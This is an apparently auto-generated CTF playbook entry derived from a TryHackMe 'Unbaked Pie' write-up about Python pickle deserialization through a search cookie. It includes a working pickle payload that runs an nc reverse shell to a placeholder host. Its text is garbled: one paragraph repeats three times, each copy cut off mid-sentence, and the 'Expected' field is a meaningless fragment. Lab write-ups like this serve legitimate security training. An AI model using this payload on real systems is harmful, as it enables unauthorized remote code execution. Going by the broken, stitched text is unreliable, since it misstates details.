# Unbaked Pie

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-9AFF5BBA7208CCD1`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/unbakedpie.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/unbakedpie.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `deserialization`
**Platform:** TryHackMe
**Difficulty:** 

## Description

Enumeration revealed a single port, 5003. On that port was a website talking about pies and pickles, nice puns around python and the pickle serialization library. Sure enough, the search functionality would set a cookie with a pickle value. Exploiting this is a bit tricky, mainly because the website didn't respond to malformed cookies (it instead would crash generally if the search page is accessed via a GET). This deflected me for a bit, as I tried to find the right place where the cookie value was read. However, in actuality the value IS read on the GET /search, it just crashes anyway, so replacing the cookie and requesting this page is the entry point. The second issue was that the standa

## Concept

Enumeration revealed a single port, 5003. On that port was a website talking about pies and pickles, nice puns around python and the pickle serialization library. Sure enough, the search functionality would set a cookie with a pickle value. Exploiting this is a bit tricky, mainly because the website didn't respond to malformed cookies (it instead would crash generally if the search page is accessed via a GET). This deflected me for a bit, as I tried to find the right place where the cookie value was read. However, in actuality the value IS read on the GET /search, it just crashes anyway, so replacing the cookie and requesting this page is the entry point. The second issue was that the standa

## Objective

Reproduce the documented solution for Unbaked Pie and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Foothold

## Tools

wget, netcat, python, file, hydra, docker

## Phases

### exploitation: Foothold

Enumeration revealed a single port, 5003. On that port was a website talking about pies and pickles, nice puns around python and the pickle serialization library. Sure enough, the search functionality would set a cookie with a pickle value. Exploiting this is a bit tricky, mainly because the website didn't respond to malformed cookies (it instead would crash generally if the search page is accessed via a GET). This deflected me for a bit, as I tried to find the right place where the cookie value

```python3
import pickle
import base64
import os

class RCE:
    def __reduce__(self):
        cmd = ('nc -e /bin/bash {target_ip} 4444')
        return os.system, (cmd,)

if __name__ == '__main__':
    pickled = pickle.dumps(RCE())
    print(base64.urlsafe_b64encode(pickled))
```

**Expected:** revealed a single port, 5003.

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/unbakedpie.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/unbakedpie.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
